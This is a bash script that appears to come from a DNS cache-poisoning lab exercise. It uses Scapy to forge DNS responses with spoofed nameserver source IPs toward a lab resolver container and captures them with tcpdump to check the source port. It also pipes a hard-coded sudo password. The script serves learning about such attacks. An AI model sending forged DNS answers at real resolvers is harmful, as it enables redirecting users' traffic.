#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }

echo "=== 模板里的源端口（应该是 00 35 = 53）"
xxd -s 20 -l 8 /home/seed/lab13/remote/volumes/ip_resp.bin

echo "=== 用 Scapy 从两个源各发一个，抓包对比"
c local-dns-server-10.9.0.53 pkill tcpdump
printf 'dees\n' | $D docker exec -d local-dns-server-10.9.0.53 tcpdump -i eth0 -n -s0 -w /tmp/cap4.pcap 'udp and dst port 33333 and not src port 53'
sleep 1
printf 'dees\n' | $D python3 - <<'PY' 2>&1 | tail -5
from scapy.all import *
for src in ["172.64.32.162", "173.245.58.162"]:
    p = IP(src=src, dst="10.9.0.53")/UDP(sport=53, dport=33333, chksum=0)/DNS(
        id=0x4242, qr=1, aa=1, qdcount=1, ancount=1,
        qd=DNSQR(qname="zzz.example.com"),
        an=DNSRR(rrname="zzz.example.com", type="A", ttl=60, rdata="8.8.8.8"))
    send(p, verbose=0)
    print("sent", src)
PY
sleep 2
c local-dns-server-10.9.0.53 pkill -INT tcpdump
sleep 1
echo "--- 抓到的包（源端口应为 53）"
c local-dns-server-10.9.0.53 tcpdump -r /tmp/cap4.pcap -nn 2>&1 | head -6
echo "=== DONE"
